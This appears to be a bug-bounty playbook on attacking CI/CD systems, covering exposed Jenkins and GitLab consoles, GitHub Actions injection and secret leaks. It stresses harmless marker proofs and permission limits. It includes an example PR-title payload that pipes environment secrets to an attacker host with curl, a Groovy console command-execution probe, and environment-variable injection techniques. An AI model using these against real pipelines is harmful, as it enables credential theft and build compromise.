---
name: ci_cd_pipelines
description: CI/CD attack surface — exposed Jenkins/GitLab/Argo consoles, GitHub Actions injection and pull_request_target, secrets in build logs and artifacts, cache poisoning, and self-hosted runner abuse
---

# CI/CD Pipelines

Build systems hold the keys to production: cloud credentials, signing keys,
registry tokens, deploy SSH keys. Two ways in for a bug hunter: **exposed CI
infrastructure** (consoles, logs, artifacts) and **pipeline injection** through
inputs the pipeline trusts (PR titles, branch names, issue comments, forked code).

## Attack surface

| Surface | Where |
|---|---|
| Jenkins | `jenkins.`, `ci.`, `build.` hosts; `/script` (Groovy console), `/manage`, `/asynchPeople/`, `/job/*/lastBuild/consoleText`, `/whoAmI` |
| GitLab | `/explore`, public project pipelines `/-/pipelines`, job logs, artifacts, `/-/ci/lint`, runners |
| GitHub Actions | `.github/workflows/*.yml` in the org's public repos, run logs, artifacts, caches |
| Others | Travis/CircleCI public logs, TeamCity (`/guestAuth/`), Argo CD (`/api/v1/applications`), Drone, Buildkite, Bamboo, Spinnaker, Tekton dashboards |
| Artifact/registry | Artifactory/Nexus anonymous access, container registries, npm/PyPI org packages (`custom/npx_confusion`) |

Find hosts with `subfinder`/`httpx` and the `search_dorks` queries; find workflows by
cloning the org's public repos.

## Detection — exposed infrastructure

| Probe | Vulnerable signal |
|---|---|
| `GET /script` on Jenkins (anonymous) | Groovy console loads — anonymous RCE (critical; prove with `println "id".execute().text` only if the program allows, otherwise stop at the page) |
| `GET /api/json?tree=jobs[name]`, `/asynchPeople/`, `/computer/api/json` | anonymous read: job names, users, agents |
| `/job/<name>/lastBuild/consoleText`, `/job/<name>/ws/` | logs/workspace with secrets |
| Jenkins `/signup` | self-registration enabled → authenticated read (and often build) |
| TeamCity `/guestAuth/app/rest/builds`, Argo CD `/api/v1/applications` without token | anonymous project/app data, sometimes secrets |
| GitLab public project job logs and artifacts | `printenv`, `set -x` traces, `.env` files, kubeconfigs |
| Travis/CircleCI public logs for the org's repos | tokens printed in logs |

Scan logs and artifacts you download with `trufflehog filesystem --only-verified`,
then validate with `secret_validation`.

## Detection — GitHub Actions injection

Read every workflow in the org's public repos:

| Pattern in the workflow | Why it's dangerous | Proof |
|---|---|---|
| `on: pull_request_target` (or `workflow_run`) **and** `actions/checkout` with `ref: ${{ github.event.pull_request.head.sha }}` then `run:` / build steps | runs fork PR code with the base repo's secrets and write token ("pwn request") | not something to prove on their repo — see below |
| `run:` lines interpolating `${{ github.event.issue.title }}`, `.body`, `.pull_request.title`, `.head_ref`, `.comment.body`, `.review.body`, `github.event.pages.*.page_name`, commit messages | shell injection: a PR title like `"; curl attacker.tld/$(env|base64 -w0) #` runs in the job | |
| `issue_comment` triggers that run commands from comments without an author-association check | any user triggers privileged runs | |
| Self-hosted runners (`runs-on: self-hosted`) on public repos | fork PRs execute on the company's machine/network | |
| `actions/cache` keys shared between untrusted and release workflows | cache poisoning into release builds | |
| Third-party actions pinned by tag (`@v1`) rather than SHA | upstream compromise path (hardening, low) | |
| `permissions: write-all` or default write `GITHUB_TOKEN` | blast radius | |
| `echo "NAME=${{ github.event... }}" >> $GITHUB_ENV` (or `$GITHUB_OUTPUT`, `core.exportVariable`, `core.setOutput`) with attacker text | a newline in the value defines a second variable: `LD_PRELOAD`, `NODE_OPTIONS`, `BASH_ENV`, `PATH` → code execution in **later** steps, even ones that never touch the input; multi-line `<<EOF` delimiters can be closed early by text containing the delimiter (GitHub #1625652 `core.exportVariable` delimiter injection, $4,617) | |
| Untrusted text written to a file that a later step `source`s, `eval`s, or passes to `bash -c` / `node -e` | second-order injection | |
| Artifacts from a fork-triggered workflow downloaded and executed/extracted by a privileged `workflow_run` job | artifact poisoning: zip slip or a planted script in the trusted job | |

Static check: `opengrep` / `semgrep` rules for GitHub Actions (`p/github-actions`)
over the cloned `.github/workflows`, or grep:

```bash
rg -n 'pull_request_target|workflow_run|\$\{\{\s*github\.event\.(issue|pull_request|comment|review|head_commit|pages)' .github/workflows
rg -n 'GITHUB_ENV|GITHUB_OUTPUT|exportVariable|setOutput|download-artifact' .github/workflows
```

Proving injection without harming the org: most programs **do not** want you to
open malicious PRs against production repos. Report the vulnerable workflow with
the exact trigger, the injected expression, a payload that would only print a
marker (e.g. a PR title `a";echo MARKER;#`), and the secrets/permissions in
scope of that job. If the program explicitly allows it, open the PR from a fork
with a harmless marker and show the marker in the run log — never exfiltrate secrets.

## Real-world patterns

`search_disclosed_reports(query="jenkins script console")`, `query="github actions"`, `query="travis ci log token"`:

- Snapchat #231460 — open production Jenkins; #258117 — RCE/LFI on a test Jenkins.
- DoD #768266, Ubiquiti #403402 — public Jenkins with `/script` enabled.
- Udemy #182104 — exposed Jenkins dashboard led to source disclosure.
- HackerOne #215625, Grammarly #496937, Tron #472651 — tokens and keys in Travis CI logs.
- GitLab #894569 — running pipeline jobs as an arbitrary user; #1439593 — file read via bulk-import pipeline.
- Linux Foundation #2410111 — Docker secret disclosure through GitHub Actions cache poisoning.
- GitHub #3527771 — label manipulation compromising Actions label checks.

## Proof standard

- Exposed consoles: the URL, unauthenticated request and response showing the console/data, and what it gives (job list with prod deploy jobs, credentials store, script console).
- Leaked secrets: the log/artifact URL and line, validated per `secret_validation`.
- Workflow injection: file path and line in the repo at a specific commit, the trigger an outsider controls, and the secrets/permissions reachable. Include a harmless marker PoC only when allowed.

## Anti-patterns

- Executing commands on an exposed Jenkins/Argo beyond a single harmless identity check, or modifying jobs.
- Opening PRs/issues with payloads on the org's repos without explicit permission.
- Reporting tag-pinned actions or missing `permissions:` blocks as high — they're hardening.
- Reporting logs that contain only masked secrets (`***`).

## Tells from disclosed reports
- **Dependency confusion** on npm, PyPI and RubyGems (PayPal $30k, Yelp, Basecamp): internal names from source maps, lockfiles or errors that are unclaimed publicly.
- **Build-cache poisoning** led to RCE and secret theft (Mozilla fxa, $8k). CI runners read or poisoned other projects' caches (GitLab $2k).
- **`pull_request_target` and untrusted PR code with secrets** in org repos. Delimiter injection in `core.exportVariable` (GitHub $4.6k).
- **Running pipelines as another user** (GitLab $12k) via mirror plus trigger tricks.
